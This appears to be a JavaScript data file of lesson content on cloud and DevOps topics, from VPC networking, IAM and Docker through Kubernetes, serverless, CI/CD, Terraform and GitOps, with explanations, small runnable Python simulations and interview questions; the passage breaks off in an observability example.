// More for cloud/DevOps and security: deeper notes, runnable examples, more questions with follow-ups,
// and new lessons on VPC networking, IAM, cloud cost, threat modelling and secrets management.

MORE({id:"cloud.intro",
deep:`<p><b>Why cloud:</b> pay-as-you-go instead of buying servers, elasticity (scale up and down in minutes), managed services (databases, queues, ML) that remove operational work, and global reach. <b>Shared responsibility:</b> the provider secures the physical infrastructure and the services; you secure your configuration, identities, data and code (more of it the lower you go: IaaS &gt; PaaS &gt; SaaS). <b>Geography:</b> regions (independent geographic areas) contain availability zones (separate datacenters with independent power and networking). <b>Trade-offs:</b> vendor lock-in, cost surprises at scale, data residency rules; some companies repatriate stable workloads to their own hardware.</p>`,
ex:[{t:"Why spread across availability zones: availability arithmetic",code:R`def parallel(*ps):                      # system works if ANY copy works
    fail = 1
    for p in ps: fail *= (1 - p)
    return 1 - fail
def serial(*ps):                        # system works only if ALL parts work
    r = 1
    for p in ps: r *= p
    return r
az = 0.995
fmt = lambda p: f"{p * 100:.4f}% (~{(1 - p) * 525_600:,.0f} min down/year)"
print("one AZ:            ", fmt(az))
print("two AZs:           ", fmt(parallel(az, az)))
print("three AZs:         ", fmt(parallel(az, az, az)))
print("2 AZs + a DB at 99.95% + an LB at 99.99% in series:", fmt(serial(parallel(az, az), 0.9995, 0.9999)))`,run:true}],
q:[{q:"What is the shared responsibility model? Give examples of each side.",a:`<p>The provider is responsible for security <i>of</i> the cloud: datacenters, hardware, hypervisors, the managed services' internals. The customer is responsible for security <i>in</i> the cloud: IAM users and permissions, network rules, encryption settings, patching their VMs and containers, application code and data. Most cloud breaches come from customer misconfiguration (public buckets, leaked keys, overly broad permissions).</p>`,
 f:[["How does responsibility shift with serverless?","The provider also manages the OS and runtime; you still own code, dependencies, permissions and data."]]}],
fx:{0:[["Your app runs on a PaaS and now needs a system library that isn't installed there. What can you do?","First check whether the platform also takes a container. Many do: then you pack the library into it, and the provider still looks after the machines. If not, run only this one job on a virtual machine, and leave the rest where it is. If such cases pile up, PaaS is the wrong level for your app. That's its price: less work, but somebody else decides what's possible."]]}});

MORE({id:"cloud.aws",
deep:`<p><b>Service map (AWS name / GCP / Azure):</b> compute: EC2 / Compute Engine / Virtual Machines; containers: ECS, EKS / GKE / AKS; serverless: Lambda / Cloud Run functions / Azure Functions; object storage: S3 / Cloud Storage / Blob; relational: RDS, Aurora / Cloud SQL, AlloyDB / Azure SQL; NoSQL: DynamoDB / Firestore, Bigtable / Cosmos DB; cache: ElastiCache / Memorystore; queues and streams: SQS, SNS, Kinesis / Pub/Sub / Service Bus, Event Hubs; CDN: CloudFront / Cloud CDN / Front Door; DNS: Route 53 / Cloud DNS; identity: IAM; secrets: Secrets Manager; monitoring: CloudWatch / Cloud Monitoring / Azure Monitor; warehouse: Redshift / BigQuery / Synapse.</p>`,
ex:[{t:"A rough monthly cost estimate for a small web app (illustrative prices)",code:R`PRICES = {"vm_hour": 0.0416, "db_hour": 0.068, "lb_hour": 0.0225, "storage_gb": 0.023, "egress_gb": 0.09,
          "lambda_gb_s": 0.0000166667, "lambda_req_m": 0.20}
H = 730                                                   # hours in a month
vm_stack = {"2 app VMs": 2 * PRICES["vm_hour"] * H, "managed Postgres": PRICES["db_hour"] * H,
            "load balancer": PRICES["lb_hour"] * H, "100 GB object storage": 100 * PRICES["storage_gb"],
            "200 GB egress": 200 * PRICES["egress_gb"]}
for k, v in vm_stack.items(): print(f"  {k:24} \x24{v:8.2f}")
print(f"  {'total':24} \x24{sum(vm_stack.values()):8.2f}")
def lambda_cost(requests_m, ms=120, gb=0.5):
    return requests_m * PRICES["lambda_req_m"] + requests_m * 1e6 * ms / 1000 * gb * PRICES["lambda_gb_s"]
for r in (1, 10, 100): print(f"serverless compute for {r:3}M requests/month: \x24{lambda_cost(r):8.2f}")`,run:true}],
q:[{q:"Which AWS services would you use for a file upload and processing pipeline?",a:R`<p>The client uploads straight to storage, a queue remembers the work, and workers do it:</p>
<ul><li>My API gives the client a <b>presigned URL</b>, and the file goes directly to S3. My servers never carry the bytes. Big files go up in parts (multipart upload).</li>
<li>S3 reports the new file to an <b>SQS</b> queue. If 1,000 files come at once, they wait there.</li>
<li><b>Workers</b> take the jobs: Lambda for short ones such as thumbnails, containers on ECS for long ones such as videos, because a Lambda function may run for 30 minutes at most.</li>
<li>They write the results to another bucket and the status to DynamoDB or RDS. Only then do they delete the message.</li></ul>
<p>What fails several times goes to a dead-letter queue, where somebody can look at it. CloudFront delivers the results. And each part gets an IAM role that allows only what it needs.</p>`,f:[["Why pre-signed URLs?","They grant time-limited permission to upload one object, so large files bypass your servers and your credentials stay private."]]}],
fx:{0:[["One zone goes dark. What do your users notice of it?","If each part also runs in a second zone, only a short break. The load balancer soon leaves out the dead machines. The weak spot is the database: if the primary was there, nothing can be saved until the standby takes over, with RDS usually after one or two minutes. And if the cache was only in this zone, all its questions now hit the database just as it starts."]]}});

CON({id:"cloud.vpc",d:"cloud",lv:2,after:"cloud.aws",n:"Cloud networking: VPCs, subnets and security groups",
eli5:`A VPC is your own private, fenced-off neighbourhood inside the cloud. Some streets face the public road (public subnets), others are gated (private subnets). Security groups are the bouncers at each building's door, deciding who may come in.`,
body:`<ul><li><b>VPC:</b> an isolated virtual network with an IP range (e.g. 10.0.0.0/16) in one region.</li>
<li><b>Subnets:</b> slices of the range in one availability zone. <b>Public</b> subnets route to an internet gateway (load balancers, bastions); <b>private</b> subnets don't (app servers, databases) and reach the internet outbound via a <b>NAT gateway</b>.</li>
<li><b>Route tables</b> decide where traffic goes (local, internet gateway, NAT, peering, VPN).</li>
<li><b>Security groups:</b> stateful allow-lists attached to instances (return traffic automatically allowed); can reference other security groups ("allow 5432 only from the app tier's group"). <b>Network ACLs:</b> stateless, subnet-level, allow and deny rules.</li>
<li><b>Connecting networks:</b> VPC peering, transit gateways, site-to-site VPN, Direct Connect; <b>private endpoints</b> (PrivateLink) reach cloud services like S3 without the public internet.</li></ul>
<p><b>Typical three-tier layout:</b> public subnets with the load balancer; private app subnets; isolated data subnets; each tier's security group only accepts traffic from the tier in front of it; across at least two AZs.</p>`,
keys:["Public subnet = route to an internet gateway; private = no inbound internet.","NAT gateway gives private subnets outbound access.","Security groups: stateful, allow-only, can reference other groups.","Databases live in private subnets, reachable only from the app tier."],
q:[{q:"Design the network for a web app with a load balancer, app servers and a database.",a:`<p>A VPC (10.0.0.0/16) across two or three AZs. Public subnets: the load balancer (and NAT gateways). Private app subnets: app servers or containers, outbound internet via NAT. Private data subnets: the database, no internet route. Security groups: LB accepts 443 from anywhere; app accepts its port only from the LB's group; DB accepts 5432 only from the app's group. Admin access via SSM Session Manager instead of public SSH.</p>`,
 f:[["Why reference security groups instead of IP ranges?","Instances come and go with autoscaling; group membership follows them automatically."],["How do private instances pull OS updates?","Through the NAT gateway, or via private endpoints and internal package mirrors."]]},
 {q:"Security groups vs network ACLs?",a:R`<p>A security group filters at each machine and remembers connections. A network ACL (NACL) filters at the edge of a subnet and remembers nothing.</p>
<ul>
<li><b>Security group:</b> it belongs to the network interface of a server, a database or a load balancer. It has only rules that allow, and all of them are looked at together. If a request may come in, the answer may go out again (stateful). As the source, a rule can name another group: "port 5432, only from the app servers". That stays right when servers come and go.</li>
<li><b>Network ACL:</b> it checks everything that enters or leaves the subnet. Its rules are numbered, they allow or deny, and the first one that fits decides. It only knows address ranges (CIDR), and answers need a rule of their own (stateless).</li>
</ul>
<p>So the exact rules go into security groups. The network ACL usually lets everything through, or it blocks something for the whole subnet, such as addresses that attack us.</p>`,
 f:[["Why might a NACL break responses?","Being stateless, it must explicitly allow outbound ephemeral ports (1024–65535) for replies to inbound requests."]]},
 {q:"Why are NAT gateway costs a common surprise, and how do you reduce them?",a:`<p>NAT gateways charge per hour and per GB processed, so private workloads pulling container images, calling cloud APIs or moving data through NAT can rack up large bills. Use gateway/interface endpoints for S3, DynamoDB, ECR and other services, cache images, and keep heavy traffic inside the VPC.</p>`,
 f:[["Which traffic is free inside a region?","Traffic within one AZ on private IPs is typically free; cross-AZ traffic is billed per GB, so chatty services may be co-located."]]}],
ex:[{t:"Evaluating security group rules for traffic between tiers",code:R`import ipaddress
groups = {
  "sg-lb":  [{"port": 443, "from": "0.0.0.0/0"}],
  "sg-app": [{"port": 8000, "from": "sg-lb"}],
  "sg-db":  [{"port": 5432, "from": "sg-app"}],
}
instances = {"lb-1": ("10.0.1.10", "sg-lb"), "app-1": ("10.0.11.20", "sg-app"), "db-1": ("10.0.21.5", "sg-db")}
def allowed(src_ip, src_group, dst, port):
    for rule in groups[instances[dst][1]]:
        if rule["port"] != port: continue
        src = rule["from"]
        if src.startswith("sg-") and src == src_group: return True
        if not src.startswith("sg-") and ipaddress.ip_address(src_ip) in ipaddress.ip_network(src): return True
    return False
tests = [("internet", "203.0.113.9", None, "lb-1", 443), ("lb", "10.0.1.10", "sg-lb", "app-1", 8000),
         ("app", "10.0.11.20", "sg-app", "db-1", 5432), ("internet", "203.0.113.9", None, "db-1", 5432),
         ("lb", "10.0.1.10", "sg-lb", "db-1", 5432)]
for name, ip, g, dst, port in tests:
    print(f"{name:8} -> {dst}:{port:<5} {'ALLOW' if allowed(ip, g, dst, port) else 'deny'}")
vpc = ipaddress.ip_network("10.0.0.0/16")
print("subnet plan:", [str(s) for s in list(vpc.subnets(new_prefix=20))[:6]])`,run:true}],
rel:{c:["net.ip","sec.firewall","cloud.aws"]}});

CON({id:"cloud.iam",d:"cloud",lv:2,after:"cloud.vpc",n:"Cloud identity and access management (IAM)",
eli5:`IAM is the cloud's badge system. Every person and every program gets a badge listing exactly which doors it may open. Good IAM gives each badge only the doors it truly needs, and badges for programs expire on their own.`,
body:`<ul><li><b>Principals:</b> users (people, ideally via single sign-on), groups, and <b>roles</b> (identities assumed temporarily by services, workloads or people, issuing short-lived credentials).</li>
<li><b>Policies:</b> JSON documents of statements: Effect (Allow/Deny), Action (s3:GetObject), Resource (an ARN), optional Conditions (source IP, MFA, tags). By default everything is denied; an explicit Deny beats any Allow.</li>
<li><b>Policy types:</b> identity-based (attached to the principal), resource-based (S3 bucket policies, KMS key policies), permission boundaries and organisation-wide service control policies (guardrails).</li>
<li><b>Workload identity:</b> instances, Lambda functions and Kubernetes pods get roles automatically (instance profiles, IRSA/workload identity); CI systems use OIDC federation; no long-lived access keys.</li>
<li><b>Least privilege:</b> start narrow, use access analysers and last-used data to trim, separate accounts per environment, require MFA, and audit with CloudTrail.</li></ul>`,
keys:["Default deny; explicit Deny overrides Allow.","Roles with short-lived credentials beat long-lived access keys.","Least privilege, scoped to specific actions and resources.","Separate accounts per environment; SSO for people; OIDC for CI."],
q:[{q:"How should a GitHub Actions workflow deploy to AWS without storing access keys?",a:R`<p>With OIDC federation: the workflow shows AWS who it is, and gets credentials that soon expire. No key is stored anywhere.</p>
<p>Each job can ask GitHub for a signed token that says which repository, branch or environment it comes from. In AWS, I register GitHub as an identity provider and create a role. Its trust policy accepts only tokens from this repository and this branch or environment. The job exchanges its token for credentials of this role, by default for one hour.</p>
<p>So no key can leak, but a bad job could still use the role. That's why the role may only do what this deployment needs, staging and production have a role each, and production waits for an approval. Actions from other people are pinned to a fixed commit, so that nobody can slip new code into the job. A secret that is still needed can only be read in the protected environment, and it's masked in the logs.</p>`,
 f:[["Why restrict the trust policy to a branch or environment?","Otherwise any workflow in the repository, including one from a pull request branch, could assume the deploy role."]]},
 {q:"An S3 bucket's data leaked publicly. What controls would have prevented it?",a:`<p>Account-level S3 Block Public Access, bucket policies denying non-TLS and public access, least-privilege IAM (no wildcard s3:* on *), service control policies preventing public ACLs, encryption with KMS keys whose policies limit who can decrypt, monitoring (Config rules, Access Analyzer alerts), and CloudTrail data events to audit access.</p>`,
 f:[["Why does a KMS key policy add protection?","Even if the bucket becomes readable, objects encrypted with a customer-managed key can't be decrypted without kms:Decrypt permission."]]},
 {q:"How is an IAM request evaluated when several policies apply?",a:`<p>Start with implicit deny. If any applicable policy (SCP, boundary, identity, resource, session) has an explicit Deny matching the request, it's denied. Otherwise it must be allowed by the identity or resource policy and not blocked by organisation SCPs or permission boundaries (which only limit, never grant).</p>`,
 f:[["Do permission boundaries grant permissions?","No; they cap the maximum permissions an identity policy can give."]]}],
ex:[{t:"A policy evaluator: default deny, explicit deny wins, wildcards and conditions",code:R`from fnmatch import fnmatch
policies = [
  {"Effect": "Allow", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::reports/*"},
  {"Effect": "Allow", "Action": "s3:*", "Resource": "arn:aws:s3:::scratch/*"},
  {"Effect": "Deny", "Action": "s3:*", "Resource": "arn:aws:s3:::reports/secret/*"},
  {"Effect": "Allow", "Action": "ec2:StopInstances", "Resource": "*", "Condition": {"mfa": True}},
]
def evaluate(action, resource, ctx):
    matching = [p for p in policies if fnmatch(action, p["Action"]) and fnmatch(resource, p["Resource"])
                and all(ctx.get(k) == v for k, v in p.get("Condition", {}).items())]
    if any(p["Effect"] == "Deny" for p in matching): return "DENY (explicit)"
    if any(p["Effect"] == "Allow" for p in matching): return "ALLOW"
    return "deny (implicit default)"
for action, res, ctx in [("s3:GetObject", "arn:aws:s3:::reports/q1.pdf", {}), ("s3:PutObject", "arn:aws:s3:::reports/q1.pdf", {}),
                         ("s3:GetObject", "arn:aws:s3:::reports/secret/salaries.csv", {}), ("s3:DeleteObject", "arn:aws:s3:::scratch/tmp.txt", {}),
                         ("ec2:StopInstances", "i-123", {"mfa": False}), ("ec2:StopInstances", "i-123", {"mfa": True})]:
    print(f"{action:18} {res.split(':::')[-1]:28} -> {evaluate(action, res, ctx)}")`,run:true}],
rel:{c:["sec.authz","cloud.vpc","sec.secrets"]}});

MORE({id:"cloud.vm",
deep:`<p><b>Virtualisation:</b> a hypervisor (type 1 bare-metal like KVM, Xen, ESXi, Hyper-V; type 2 hosted like VirtualBox) multiplexes hardware between guest VMs, using CPU virtualisation extensions (Intel VT-x, AMD-V) and often hardware offload (AWS Nitro). <b>Choosing instances:</b> families by ratio of CPU, memory, storage and accelerators; burstable instances; spot/preemptible capacity at up to ~90% discount, interruptible (great for batch and stateless workers); reserved instances and savings plans for steady load; autoscaling groups replace unhealthy instances and scale on metrics. Golden images or user-data scripts configure instances; treat them as cattle, not pets.</p>`,
ex:[{t:"Bin-packing containers onto VMs: how many nodes do we need?",code:R`def first_fit_decreasing(pods, node_cpu, node_mem):
    nodes = []
    for name, cpu, mem in sorted(pods, key=lambda p: (p[1], p[2]), reverse=True):
        for n in nodes:
            if n["cpu"] + cpu <= node_cpu and n["mem"] + mem <= node_mem:
                n["cpu"] += cpu; n["mem"] += mem; n["pods"].append(name); break
        else:
            nodes.append({"cpu": cpu, "mem": mem, "pods": [name]})
    return nodes
pods = [("api", 1.0, 2), ("api", 1.0, 2), ("api", 1.0, 2), ("worker", 2.0, 4), ("worker", 2.0, 4),
        ("cache", 0.5, 6), ("cron", 0.25, 0.5), ("web", 0.5, 1), ("web", 0.5, 1)]
for i, n in enumerate(first_fit_decreasing(pods, node_cpu=4, node_mem=8)):
    print(f"node {i}: cpu {n['cpu']}/4, mem {n['mem']}/8 GB -> {n['pods']}")`,run:true}],
q:[{q:"When would you use spot instances, and how do you handle interruptions?",a:`<p>For fault-tolerant, flexible workloads: batch jobs, CI runners, data processing, stateless web workers in a mixed fleet, ML training with checkpoints. Handle the interruption notice (two minutes on AWS, 30 seconds or less on other clouds) by draining work, checkpointing progress, diversifying across instance types and AZs, and keeping a baseline of on-demand capacity.</p>`,
 f:[["Why diversify instance types?","Spot capacity is per type and AZ; spreading reduces the chance of losing everything at once."]]}],
fx:{0:[["Containers share the kernel of their computer. How can a Linux container run on your Mac, then?","There's a virtual machine in between. Docker Desktop, for example, starts a small one with Linux in it, and the containers share its kernel, not the Mac's. You notice it in two ways: it takes memory of its own, even when your containers do little, and files from the Mac's disk arrive more slowly. On a Linux server, containers run directly on its kernel, so both go away."]]}});

MORE({id:"cloud.docker",
deep:`<p><b>Image best practices:</b> small, trusted base images (python:3.12-slim, distroless); multi-stage builds; order layers for caching (dependencies before source); pin versions; .dockerignore; run as a non-root user; one process per container; configuration via environment variables; log to stdout; a HEALTHCHECK or orchestrator probes; scan images for vulnerabilities; tag immutably (git SHA) rather than relying on latest. <b>Compose</b> runs multi-container setups locally (app + Postgres + Redis) with networks and volumes.</p>`,
ex:[{t:"Docker layer caching: which steps rebuild after a code change?",code:R`import hashlib
def build(steps, files, cache):
    parent, report = "", []
    for step in steps:
        inputs = step + "".join(files[f] for f in files if step.startswith("COPY") and f in step)
        key = hashlib.sha256((parent + inputs).encode()).hexdigest()[:10]
        report.append(("cached " if key in cache else "REBUILD") + "  " + step); cache.add(key); parent = key
    return report
good = ["FROM python:3.12-slim", "COPY requirements.txt .", "RUN pip install -r requirements.txt", "COPY app.py .", "CMD python app.py"]
bad = ["FROM python:3.12-slim", "COPY requirements.txt app.py .", "RUN pip install -r requirements.txt", "CMD python app.py"]
for name, steps in (("dependencies first", good), ("everything copied together", bad)):
    cache = set(); files = {"requirements.txt": "flask==3.0", "app.py": "v1"}
    build(steps, files, cache); files["app.py"] = "v2"             # edit the code only
    print(name + ":"); print("  " + "\n  ".join(build(steps, files, cache)))`,run:true}],
q:[{q:"Why shouldn't containers run as root?",a:`<p>If an attacker exploits the app, root inside the container makes escaping to the host (via kernel bugs, mounted sockets, or misconfigured capabilities) far easier and lets them modify the container's files. Create an unprivileged user in the Dockerfile (USER app), drop capabilities, use read-only file systems where possible.</p>`,
 f:[["What's dangerous about mounting /var/run/docker.sock into a container?","It gives the container control of the Docker daemon, effectively root on the host."]]}],
fx:{0:[["With <code>USER 1000</code>, your app can't save an uploaded picture in <code>/app</code>. Why, and what do you do?","Everything that <code>COPY</code> brings in belongs to root, so user 1000 can normally only read it. You could give this user the folder. But then somebody who breaks in through the app can also change its code. So the pictures go outside, because the next release throws this container away anyway: into object storage, or into a volume that user 1000 may write to. For short-lived files, there's <code>/tmp</code>."]]}});

MORE({id:"cloud.k8s",
deep:`<p><b>Objects:</b> Pod (one or more containers sharing network and storage), Deployment (desired replicas with rolling updates), Service (stable virtual IP and DNS name load-balancing to pods), Ingress/Gateway (HTTP routing from outside), ConfigMap and Secret, StatefulSet (stable identities and volumes for databases), DaemonSet (one pod per node), Job/CronJob, HorizontalPodAutoscaler, PersistentVolumeClaim, Namespace. <b>Control loop:</b> you declare desired state; controllers watch and reconcile actual state toward it. <b>Pods need:</b> resource requests (for scheduling) and limits, readiness probes (receive traffic only when ready), liveness probes (restart when stuck), and graceful shutdown handling.</p>`,
ex:[{t:"A rolling update with maxSurge and maxUnavailable, simulated",code:R`def rolling_update(replicas=4, max_surge=1, max_unavailable=1):
    old, new_ready, new_starting, step = replicas, 0, 0, 0
    while old > 0 or new_starting > 0:
        step += 1
        new_ready += new_starting; new_starting = 0                    # pods started last step are ready now
        total = old + new_ready
        can_kill = max(0, min(old, total - (replicas - max_unavailable)))
        old -= can_kill
        can_start = max(0, min(replicas + max_surge - (old + new_ready), replicas - new_ready))
        new_starting = can_start
        print(f"step {step}: old v1={old} new v2 ready={new_ready} starting={new_starting}  serving={old + new_ready}")
        if new_ready == replicas and old == 0: break
rolling_update()`,run:true}],
q:[{q:"What's the difference between readiness and liveness probes, and what goes wrong if you confuse them?",a:`<p>Readiness says "send me traffic": failing removes the pod from Service endpoints without restarting it (e.g. during warm-up or when a dependency is down). Liveness says "I'm not stuck": failing restarts the container. Making liveness depend on a database causes cascading restarts during a DB blip; missing readiness sends traffic to pods still starting.</p>`,
 f:[["What's a startup probe for?","Slow-starting apps: it holds off liveness checks until the app has started."]]},
 {q:"Pods keep getting OOMKilled or throttled. How do requests and limits relate to this?",a:`<p>Requests reserve capacity for scheduling; limits cap usage. Exceeding the memory limit kills the container (OOMKilled); exceeding the CPU limit throttles it (latency spikes). Set requests from observed usage, memory limits with headroom, and consider omitting CPU limits for latency-sensitive services while keeping requests accurate.</p>`,
 f:[["Which QoS class gets evicted last?","Guaranteed (requests equal limits for every container), then Burstable, then BestEffort."]]}],
fx:{0:[["How does the Service avoid sending traffic to terminating pods?","Endpoints remove the pod when it starts terminating; a short preStop sleep covers propagation delay while the app drains."]]}});

MORE({id:"cloud.serverless",
deep:`<p><b>Model:</b> upload a function or container; the platform runs instances on demand, scales to zero, and bills per request and duration. <b>Characteristics:</b> cold starts (new instance initialisation adds latency: keep packages small, use provisioned concurrency or warm-up), execution time limits (30 minutes on Lambda, for years it was 15), statelessness (state in databases, caches or object storage), concurrency limits, and connection storms to databases (use proxies like RDS Proxy or HTTP-based databases). Event sources: HTTP gateways, queues, storage events, schedules, streams. Container-based serverless (Cloud Run, Fargate) relaxes many limits.</p>`,
ex:[{t:"Serverless vs an always-on server: the cost break-even point (illustrative prices)",code:R`def lambda_monthly(req_per_s, ms=100, gb=0.5):
    reqs = req_per_s * 2_592_000                                   # seconds per 30 days
    return reqs / 1e6 * 0.20 + reqs * ms / 1000 * gb * 0.0000166667
server_monthly = 2 * 0.0416 * 730 + 0.0225 * 730                    # two small VMs + load balancer
print(f"always-on: \x24{server_monthly:.2f}/month regardless of traffic")
for rps in (0.1, 1, 5, 20, 50, 100):
    l = lambda_monthly(rps)
    print(f"{rps:6} req/s -> serverless \x24{l:8.2f}  {'cheaper' if l < server_monthly else 'more expensive'}")`,run:true}],
q:[{q:"How do you avoid exhausting database connections from serverless functions?",a:`<p>Each concurrent function instance may open its own connection, so a traffic spike can open thousands. Use a connection pooler or proxy (RDS Proxy, PgBouncer), reuse connections across invocations by creating them outside the handler, cap function concurrency, or use databases with HTTP/connectionless APIs (DynamoDB, serverless Postgres drivers).</p>`,
 f:[["Why create the client outside the handler?","Warm instances reuse it on later invocations instead of reconnecting each time."]]}],
fx:{0:[["A chat needs connections that stay open. Is serverless ruled out?","No, if a gateway holds the connections for you. On AWS, API Gateway can do that: each message calls your function. The function looks up in a database who is in the room, and sends the text on through the gateway. Between two messages, none of your code is running. But the gateway ends each connection after two hours at most, so the app must be able to connect again."]]}});

MORE({id:"cloud.cicd",
deep:`<p><b>A good pipeline:</b> on every push: lint, type-check, unit tests, build an immutable artefact (container image tagged with the commit SHA), security scans (dependencies, secrets, image); on merge to main: integration tests, deploy to staging, smoke tests, then production via a progressive strategy (canary or blue-green) with automated rollback on error-rate or latency regressions. Practices: trunk-based development with short-lived branches, feature flags to decouple deploy from release, fast pipelines (caching, parallel jobs), reproducible builds, and DORA metrics (deployment frequency, lead time, change fail rate, recovery time after a failed deployment and, newer, the rework rate).</p>`,
ex:[{t:"Automated canary analysis: promote or roll back",code:R`import random
random.seed(4)
def sample(error_rate, n=2000): return sum(random.random() < error_rate for _ in range(n)), n
def canary_decision(baseline, canary, max_ratio=1.5, min_errors=5):
    (be, bn), (ce, cn) = baseline, canary
    b_rate, c_rate = be / bn, ce / cn
    verdict = "ROLL BACK" if ce >= min_errors and c_rate > max_ratio * max(b_rate, 1e-6) else "PROMOTE"
    return f"baseline {b_rate:.2%} vs canary {c_rate:.2%} -> {verdict}"
print("healthy release: ", canary_decision(sample(0.010), sample(0.011)))
print("buggy release:   ", canary_decision(sample(0.010), sample(0.035)))
for stage in (1, 5, 25, 50, 100): print(f"  traffic to new version: {stage}% (check metrics, then continue)")`,run:true}],
q:[{q:"What are feature flags and how do they change deployment?",a:`<p>Runtime switches that turn code paths on or off without redeploying. They separate deploying code from releasing features: ship dark, enable for internal users, then a percentage, then everyone; turn off instantly if something breaks; run A/B tests. Costs: flag debt (remove old flags), testing combinations, and a flag service that must be reliable.</p>`,
 f:[["How do you choose which users see a 10% rollout consistently?","Hash a stable user ID with the flag name and enable when the hash bucket is below 10%."]]}],
fx:{0:[["Your site gets 1,000 requests a minute, and 1% go to the canary. Is it enough to watch it for ten minutes?","No. That's ten requests a minute, so 100 in all. If the new version breaks 1% of them, you expect a single error, and in more than one case out of three you see none at all. With 10% of the traffic, you'd expect ten errors in the same time, and that's hard to miss. So a small site needs a bigger share or more patience."]]}});

MORE({id:"cloud.terraform",
deep:`<p><b>Workflow:</b> write HCL describing resources → <code>terraform plan</code> diffs desired configuration against the state file and real infrastructure → <code>apply</code> makes changes in dependency order. <b>State:</b> stored remotely (S3 + locking, Terraform Cloud) so a team shares it; never edit by hand; contains secrets, so protect it. <b>Structure:</b> modules for reuse, separate state per environment and component (limit blast radius), variables and outputs, data sources to read existing resources. <b>Pitfalls:</b> drift from console changes, resources replaced unexpectedly (read the plan: "forces replacement"), long-lived monolithic states. Alternatives: OpenTofu (open-source fork), Pulumi (real programming languages), CloudFormation/CDK.</p>`,
ex:[{t:"What 'terraform plan' does: diff desired configuration against actual state",code:R`desired = {"aws_s3_bucket.logs": {"versioning": True, "region": "eu-west-1"},
           "aws_instance.web": {"type": "t3.small", "ami": "ami-222"},
           "aws_sqs_queue.jobs": {"visibility_timeout": 60}}
actual = {"aws_s3_bucket.logs": {"versioning": False, "region": "eu-west-1"},
          "aws_instance.web": {"type": "t3.micro", "ami": "ami-111"},
          "aws_security_group.old": {"ingress": "0.0.0.0/0:22"}}
FORCES_REPLACEMENT = {"ami", "region"}
for addr in sorted(desired.keys() | actual.keys()):
    d, a = desired.get(addr), actual.get(addr)
    if a is None: print(f"  + create  {addr} {d}")
    elif d is None: print(f"  - destroy {addr}")
    else:
        changes = {k: (a.get(k), v) for k, v in d.items() if a.get(k) != v}
        if not changes: continue
        sym = "-/+ replace" if changes.keys() & FORCES_REPLACEMENT else "  ~ update "
        print(f"{sym} {addr} " + ", ".join(f"{k}: {o} -> {n}" for k, (o, n) in changes.items()))`,run:true}],
q:[{q:"Someone changed a resource in the cloud console. What happens on the next terraform apply, and how do you handle drift?",a:`<p>Terraform refreshes state, sees the difference from the configuration, and plans to revert the manual change (or replace the resource). Handle drift by detecting it regularly (scheduled plans), deciding whether to codify the change (update the configuration) or revert it, and preventing it by limiting console write access.</p>`,
 f:[["How do you bring an existing resource under Terraform management?","Write the matching configuration and use an import block (or terraform import), then plan until there's no diff."]]}],
fx:{0:[["In your company, everything was built by hand so far. Where do you begin?","With the next new thing, and with something small that you need twice, such as a test environment. The old database comes last: it hardly ever changes, and a mistake there costs the most. Take over one part at a time, and go on only when the plan shows no changes. And agree on one rule from the first day: what's in the files is no longer changed by hand."]]}});

MORE({id:"cloud.gitops",
deep:`<p><b>Principles:</b> the desired state of the system is declared in git; changes happen through pull requests; an agent in the cluster (Argo CD, Flux) continuously pulls and reconciles the live state toward git, and reports or corrects drift. <b>Benefits:</b> auditable history, easy rollback (git revert), no CI credentials with cluster-admin access (pull model), consistent environments. <b>Patterns:</b> separate app source and deployment config repositories; image updater bots bump tags; environment promotion via PRs between directories or branches; secrets via sealed secrets or external secret operators.</p>`,
ex:[{t:"A GitOps reconcile loop detecting and correcting drift",code:R`git_state = {"web": {"image": "web:1.4.0", "replicas": 3}, "worker": {"image": "worker:2.1.0", "replicas": 2}}
cluster = {"web": {"image": "web:1.4.0", "replicas": 5}, "worker": {"image": "worker:2.0.9", "replicas": 2},
           "old-report": {"image": "report:0.9.1", "replicas": 1}, "debug-pod": {"image": "busybox", "replicas": 1}}
applied = {"web", "worker", "old-report"}          # what the agent itself has put there. Somebody made debug-pod by hand
def reconcile(prune=True):
    actions = []
    for name, spec in git_state.items():
        live = cluster.get(name)
        if live != spec: actions.append(f"sync {name}: {live} -> {spec}"); cluster[name] = dict(spec)
    for name in sorted(applied - git_state.keys()):    # once in git, now gone from it
        if prune: actions.append(f"prune {name} (removed from git)"); del cluster[name]; applied.discard(name)
    return actions or ["in sync"]
print("\n".join(reconcile()))
git_state["web"]["image"] = "web:1.5.0"            # a merged pull request
print("\n".join(reconcile()))
print("\n".join(reconcile()))
print("not from git, so left alone:", sorted(cluster.keys() - applied))`,run:true}],
q:[{q:"How do you roll back a bad release in a GitOps setup?",a:`<p>Revert the commit that changed the deployment manifest (or the image tag) and merge it; the agent reconciles the cluster back to the previous version. The rollback is itself reviewed, recorded and reproducible. For urgent cases some tools allow a temporary manual sync to a previous revision, followed by fixing git.</p>`,
 f:[["You revert the commit, and 1.4 is running again. Ten minutes later, 1.5 is back. How can that happen?","Probably a bot did it. In many teams, a program looks for new images and writes the newest version number into Git by itself. After your revert, it sees that 1.5 is still the newest, and puts it back. So stop the bot first, and then revert. It may start again when the repaired 1.6 is there."]]}],
fx:{0:[["Somebody deletes the whole cluster by mistake. How much of it does Git bring back?","Everything that's written down there. You set up an empty cluster, install the agent and point it at the repository, and it starts all the services again. Two things don't come back: the data in the databases, and the key that opens the encrypted passwords, if it was only in the old cluster. Without it, those files are worthless. So keep a copy of both outside, and practise the rebuild."]]}});

MORE({id:"cloud.observability",
deep:`<p><b>Three signals:</b> <b>metrics</b> (cheap numeric time series for dashboards and alerts: rate, errors, duration (RED) for services; utilisation, saturation, errors (USE) for resources), <b>logs</b> (structured JSON events with context, correlation IDs; sampled at high volume), <b>traces</b> (a request's path through services as spans with timings; OpenTelemetry is the standard). Also profiles (continuous profiling) and real-user monitoring. <b>Alerting:</b> alert on symptoms users feel (SLO burn rates), not every cause; route to on-call with runbooks. Watch cardinality: labels like user_id explode metric storage.</p>`,
ex:[{t:"Why averages lie: percentiles over a latency sample",code:R`import random, statistics
random.seed(7)
lat = [random.gauss(80, 15) for _ in range(9700)] + [random.uniform(800, 3000) for _ in range(300)]   # 3% slow
lat.sort()
pct = lambda p: lat[min(len(lat) - 1, int(p / 100 * len(lat)))]
print(f"mean {statistics.mean(lat):.0f} ms | median {pct(50):.0f} | p90 {pct(90):.0f} | p99 {pct(99):.0f} | max {lat[-1]:.0f}")
print("a page making 20 backend calls hits at least one >p99 call with probability", f"{1 - 0.99 ** 20:.0%}")
import json
log = {"ts": "2026-03-15T10:00:00Z", "level": "error", "msg": "payment failed", "trace_id": "4bf92f35",
